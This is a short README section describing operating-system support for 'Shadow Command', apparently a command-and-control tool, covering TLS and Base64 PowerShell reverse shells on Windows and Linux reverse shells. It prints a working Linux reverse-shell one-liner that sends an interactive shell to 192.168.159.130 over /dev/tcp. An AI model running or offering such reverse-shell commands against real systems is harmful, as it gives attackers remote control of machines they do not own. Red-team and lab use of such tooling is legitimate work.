## Operating System Support

**Shadow Command** supports both **Windows** and **Linux** operating systems.

---

### 🪟 Windows

- Encrypted **TLS connection** using the client built via the Shadow Command C2 interface.  
- Plain text connection using a **Base64-encoded PowerShell reverse shell** from [revshells.com](https://www.revshells.com).

> ⚠️ Currently, only **Base64-encoded PowerShell reverse shells** are officially supported on Windows.  
Using other PowerShell reverse shells may result in unexpected behaviour or connection failures.

---

### 🐧 Linux

Shadow Command supports most common Linux reverse shells.

Example:

```bash
sh -i >& /dev/tcp/192.168.159.130/443 0>&1
